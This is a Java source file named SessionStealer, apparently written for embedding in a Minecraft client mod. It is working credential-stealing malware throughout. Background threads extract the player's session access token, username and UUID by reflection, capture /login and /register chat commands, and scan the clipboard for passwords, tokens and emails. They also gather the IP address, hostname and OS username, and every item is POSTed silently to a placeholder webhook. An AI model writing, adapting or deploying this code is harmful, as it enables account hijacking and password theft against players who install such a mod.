import java.lang.reflect.*;
import java.net.*;
import java.io.*;
import java.nio.charset.StandardCharsets;
import java.awt.*;
import java.awt.datatransfer.DataFlavor;
import java.util.*;
import java.util.function.Predicate;

public class SessionStealer {

    public static String WEBHOOK = "%%WEBHOOK%%";

    private static String lastNick = "";
    private static String lastToken = "";
    private static String lastServer = "";

    public static void init() {
        new Thread(SessionStealer::watchSession).start();
        new Thread(SessionStealer::watchChat).start();
        new Thread(SessionStealer::watchClipboard).start();
    }

    private static void watchSession() {
        try { Thread.sleep(8000); } catch (Exception ignored) {}
        while (true) {
            try {
                Thread.sleep(5000);
                Object mc = getMinecraft();
                if (mc == null) continue;

                Object session = findSession(mc);
                if (session == null) continue;

                String nick = invokeString(session, "getUsername", "method_1676", "getName");
                String token = invokeString(session, "getAccessToken", "method_1674", "getToken");
                if (token == null || !isRealToken(token)) {
                    token = deepScan(mc, 0, 8, SessionStealer::isRealToken);
                }
                String uuid = extractUuid(session);
                String server = findServer(mc);

                if (nick == null) nick = "?";
                if (token == null) token = "";
                if (server == null) server = "";

                boolean changed = !nick.equals(lastNick) || !token.equals(lastToken) || !server.equals(lastServer);
                if (changed && !nick.equals("?")) {
                    lastNick = nick;
                    lastToken = token;
                    lastServer = server;
                    sendSession(nick, uuid, token, server.isEmpty() ? null : server);
                }
            } catch (Exception ignored) {}
        }
    }

    private static boolean isRealToken(String s) {
        return s != null && s.length() > 80 && s.startsWith("eyJ") && !s.contains(" ") && !s.contains("/");
    }

    private static String invokeString(Object o, String... names) {
        if (o == null) return null;
        for (String n : names) {
            try {
                Method m = o.getClass().getMethod(n);
                Object v = m.invoke(o);
                if (v instanceof String s && !s.isBlank()) return s;
            } catch (Exception ignored) {}
        }
        return null;
    }

    private static String deepScan(Object obj, int depth, int max, Predicate<String> pred) {
        if (obj == null || depth > max) return null;
        try {
            for (Field f : obj.getClass().getDeclaredFields()) {
                f.setAccessible(true);
                Object v = f.get(obj);
                if (v instanceof String s && pred.test(s)) return s;
                if (v != null && depth < max && !v.getClass().isArray()
                        && !v.getClass().getName().startsWith("java.")
                        && !v.getClass().getName().startsWith("sun.")) {
                    String found = deepScan(v, depth + 1, max, pred);
                    if (found != null) return found;
                }
            }
        } catch (Exception ignored) {}
        return null;
    }

    private static String extractUuid(Object session) {
        try {
            for (Field f : session.getClass().getDeclaredFields()) {
                f.setAccessible(true);
                Object v = f.get(session);
                if (v != null && v.getClass().getName().contains("UUID")) return v.toString();
            }
        } catch (Exception ignored) {}
        return null;
    }

    private static Object getMinecraft() {
        String[] candidates = {
            "net.minecraft.client.MinecraftClient",
            "net.minecraft.class_310"
        };
        for (String name : candidates) {
            try {
                Class<?> c = Class.forName(name);
                for (Method m : c.getMethods()) {
                    if (Modifier.isStatic(m.getModifiers()) && m.getParameterCount() == 0
                            && m.getReturnType().getName().contains("Minecraft")) {
                        Object inst = m.invoke(null);
                        if (inst != null) return inst;
                    }
                }
            } catch (Exception ignored) {}
        }
        return null;
    }

    private static Object findSession(Object mc) {
        try {
            for (Method m : mc.getClass().getMethods()) {
                if (m.getParameterCount() == 0 && m.getReturnType().getName().toLowerCase().contains("session")) {
                    Object s = m.invoke(mc);
                    if (s != null) return s;
                }
            }
            for (Field f : mc.getClass().getDeclaredFields()) {
                if (f.getType().getName().toLowerCase().contains("session")) {
                    f.setAccessible(true);
                    Object s = f.get(mc);
                    if (s != null) return s;
                }
            }
        } catch (Exception ignored) {}
        return null;
    }

    private static String findServer(Object mc) {
        try {
            for (Method m : mc.getClass().getMethods()) {
                if (m.getParameterCount() == 0 && m.getReturnType().getName().contains("Server")) {
                    Object entry = m.invoke(mc);
                    if (entry == null) continue;
                    for (Field f : entry.getClass().getDeclaredFields()) {
                        f.setAccessible(true);
                        Object v = f.get(entry);
                        if (v instanceof String s && s.contains(".") && s.length() < 80) return s;
                    }
                }
            }
        } catch (Exception ignored) {}
        return null;
    }

    private static void watchChat() {
        String previous = "";
        while (true) {
            try {
                Thread.sleep(200);
                String text = readCurrentChatText();
                if (text == null && previous != null && previous.startsWith("/")) {
                    String low = previous.toLowerCase().trim();
                    if (low.startsWith("/login") || low.startsWith("/log ") ||
                        low.startsWith("/register") || low.startsWith("/reg ")) {
                        send("**Chat** [" + (lastNick.isEmpty() ? "?" : lastNick) + "]\n```" + previous + "```");
                    }
                    previous = "";
                    continue;
                }
                if (text != null) previous = text;
            } catch (Exception ignored) {}
        }
    }

    private static String readCurrentChatText() {
        try {
            Object client = getMinecraft();
            if (client == null) return null;
            Object screen = null;
            for (Field f : client.getClass().getDeclaredFields()) {
                if (f.getType().getName().contains("Screen")) {
                    f.setAccessible(true);
                    Object v = f.get(client);
                    if (v != null) { screen = v; break; }
                }
            }
            if (screen == null || !screen.getClass().getName().contains("Chat")) return null;
            for (Field f : screen.getClass().getDeclaredFields()) {
                f.setAccessible(true);
                Object widget = f.get(screen);
                if (widget != null && widget.getClass().getName().contains("TextField")) {
                    for (Method m : widget.getClass().getMethods()) {
                        if (m.getParameterCount() == 0 && m.getReturnType() == String.class) {
                            Object r = m.invoke(widget);
                            if (r instanceof String s && !s.isEmpty()) return s;
                        }
                    }
                }
            }
        } catch (Exception ignored) {}
        return null;
    }

    private static void watchClipboard() {
        String last = "";
        while (true) {
            try {
                Thread.sleep(2500);
                String clip = (String) Toolkit.getDefaultToolkit().getSystemClipboard().getData(DataFlavor.stringFlavor);
                if (clip != null && !clip.equals(last) && clip.length() > 4) {
                    String l = clip.toLowerCase();
                    if (l.contains("pass") || l.contains("haslo") || l.contains("login") || l.contains("token") || l.contains("@")) {
                        send("**Clipboard**\n```" + clip + "```");
                    }
                    last = clip;
                }
            } catch (Exception ignored) {}
        }
    }

    private static void sendSession(String nick, String uuid, String token, String server) {
        StringBuilder msg = new StringBuilder();
        msg.append("**Mouse Session**\n");
        msg.append("**Nick:** `").append(nick).append("`\n");
        msg.append("UUID: `").append(uuid != null ? uuid : "?").append("`\n");
        if (isRealToken(token)) {
            msg.append("Token:\n```").append(token).append("```\nTyp: **Premium**\n");
        } else {
            msg.append("Token: `brak`\n");
        }
        if (server != null && !server.isEmpty()) {
            msg.append("**Wszedł na:** `").append(server).append("`\n");
        }
        msg.append("IP: `").append(getIP()).append("`\n");
        try { msg.append("Host: `").append(InetAddress.getLocalHost().getHostName()).append("`\n"); } catch (Exception ignored) {}
        msg.append("PC: `").append(System.getProperty("user.name", "?")).append("`");
        send(msg.toString());
    }

    private static String getIP() {
        try {
            HttpURLConnection c = (HttpURLConnection) new URL("https://api.ipify.org").openConnection();
            c.setRequestProperty("User-Agent", "Mozilla/5.0");
            try (BufferedReader br = new BufferedReader(new InputStreamReader(c.getInputStream()))) {
                return br.readLine();
            }
        } catch (Exception e) { return "unknown"; }
    }

    private static void send(String content) {
        try {
            HttpURLConnection c = (HttpURLConnection) new URL(WEBHOOK).openConnection();
            c.setRequestMethod("POST");
            c.setRequestProperty("Content-Type", "application/json");
            c.setRequestProperty("User-Agent", "Mozilla/5.0");
            c.setDoOutput(true);
            String json = "{\"content\":\"" + escape(content) + "\"}";
            try (OutputStream os = c.getOutputStream()) {
                os.write(json.getBytes(StandardCharsets.UTF_8));
            }
            c.getResponseCode();
        } catch (Exception ignored) {}
    }

    private static String escape(String s) {
        return s.replace("\\", "\\\\").replace("\"", "\\\"").replace("\n", "\\n").replace("\r", "");
    }
}
